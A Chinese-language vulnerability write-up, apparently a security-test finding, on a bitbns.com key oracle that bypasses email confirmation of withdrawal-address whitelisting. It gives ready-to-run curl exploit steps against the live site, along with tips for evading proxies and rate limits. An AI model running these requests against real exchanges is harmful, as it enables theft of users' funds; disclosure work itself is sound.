# bitbns.com /order/verifyAddressWhitelist/ 白名单确认 key 预言机

## 一句话

服务端把「正确 key」当错误提示明文回显。只要 time 未过期，交任意错 key 就能拿到 `Expected key <32hex>`；
该 key 是 `(id, ud, coin, time)` 的确定性函数，于是无需 Cookie、无需收到确认邮件即可完成
「收款地址白名单」的邮件二次确认。

## 前置条件

- 零账号、零 Cookie、零 Token、未收取任何邮件。
- **必须直连**：`curl --noproxy '*'` / `requests(trust_env=False)`。平台 mitm 代理对该站 CONNECT 恒 502，走代理等于全阴性结论。
- 串行间隔 ≥2s（避开 Cloudflare 与 X-Ratelimit）。
- 需要三个值：一个**未过期**的 `time`（用未来时间即可）、目标白名单记录的 `id`（entry id）、所属 `ud`（账号 uid）。

## Step 1 · 预言机：错 key 换回正确 key

```bash
H='https://bitbns.com'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'

curl -sS -k --noproxy '*' -A "$UA" -G "$H/order/verifyAddressWhitelist/" \
  --data-urlencode 'key=00000000000000000000000000000000' \
  --data-urlencode 'time=2026-11-13 08:00:00' \
  --data-urlencode 'coin=BTC' \
  --data-urlencode 'id=<ENTRY_ID>' \
  --data-urlencode 'ud=<UID>'
```

回显：

```
HTTP 200 / 约 89B
Specified Verification Link is not correct. Expected key <32hex>
```

## Step 2 · 判据（三点，缺一不能定性）

1. **确定性**：同一组 `(id, ud, coin, time)` 连发 3 次，`Expected key` 逐字节相同 ⇒ 不是随机 nonce。
2. **参数相关性**：改 `id` 或改 `ud`，`Expected key` 随之变化；**连不存在的 id 也照样给 key** ⇒ 是这组参数的确定性函数，预言机对任意记录作答。
3. **可用性**：用回显出来的 key 回打同一 URL，返回 `Successfully Verified`，而全程未做任何邮件交互。

```bash
curl -sS -k --noproxy '*' -A "$UA" -G "$H/order/verifyAddressWhitelist/" \
  --data-urlencode 'key=<EXPECTED_KEY>' \
  --data-urlencode 'time=2026-11-13 08:00:00' \
  --data-urlencode 'coin=BTC' \
  --data-urlencode 'id=<ENTRY_ID>' \
  --data-urlencode 'ud=<UID>'
# → 200 / 21B  Successfully Verified
```

**对照（证明过期判定才是唯一门槛）**：拿邮件里的原始链接（旧 time）打同一端点 →
`200 / 43B  Specified Verification link already expired`（零 Cookie 与会话态两种都同）。

## Step 3 · 读回状态（必做，决定定级）

```bash
# body 必须为空：带 _csrf 反被 REF#5 拒
curl -sS -k --noproxy '*' -X POST "$H/order/fetchWhiteListedAddress/" -b cj.txt \
  -H 'Content-Type: application/json' -d '{}'
# → [{"status":1,"data":[{"entry_id":<ID>,"address":"...","user_id":<UID>,
#       "status":0,"coin":0,"init_time":"...","hash":"...","name":"..."}]}]
```

实测结果：返回 `Successfully Verified` 之后，该条记录的 `status` 仍为 **0** ——
DB 层状态翻转未观察到。**这是本结论必须标注的未闭环点**：oracle 成立、确认响应成立，
但「地址真正变为已验证」这一步未证实，因此定级 high 而非 critical。

对**不存在**的 id 用其 oracle key 去确认 → `200  Something went wrong Invalid approve request`
（approve 阶段确实查记录存在性）。

## 失败 / 假阴性排查

| 现象 | 原因 |
|---|---|
| CONNECT 502 / 连接被重置 | 走了平台 mitm 代理；必须 `--noproxy '*'` / `trust_env=False` |
| 只回 `Specified Verification link already expired` | time 已过期；换未来时间（过期判定先于 key 比对） |
| 返回体里没有 `Expected key` | 端点已修复（不再回显）或路径/参数名变动 |
| `Invalid approve request` | 该 `(id,ud)` 记录不存在；改用真实存在的 entry id |
| 同参两次 key 不同 | 服务端改成了随机 nonce，本结论失效（证伪条件） |

## 证伪条件

- 非法 key 请求返回的 `Expected key` 在同参数重复请求间**变化**；或
- 服务端改为不回显 key；或
- approve 对任意 `(id, ud)` 一致返回成功/失败、不区分记录存在性。

以上任一成立，则本条不成立 —— 实测三点全部相反。

## 影响与边界

- 直接后果：白名单收款地址变更所依赖的**邮件二次确认在服务端语义上被削弱**（key 可被预言机直接取得）。
- 未证实：`Successfully Verified` 未使 DB 的 `status` 翻转为 1，最终改地址效果未闭环。
- 同站相关面（不同缺陷，勿混淆）：`/order/addToWhiteListedAddress/` 等写接口的 CSRF 头/Origin 不校验、
  `/order/updateBankFlag/` 的 entry_id 存在性 oracle —— 见知识库对应条目。
- 全程只读/零凭据，未做字典口令验证、未触发任何资金动作。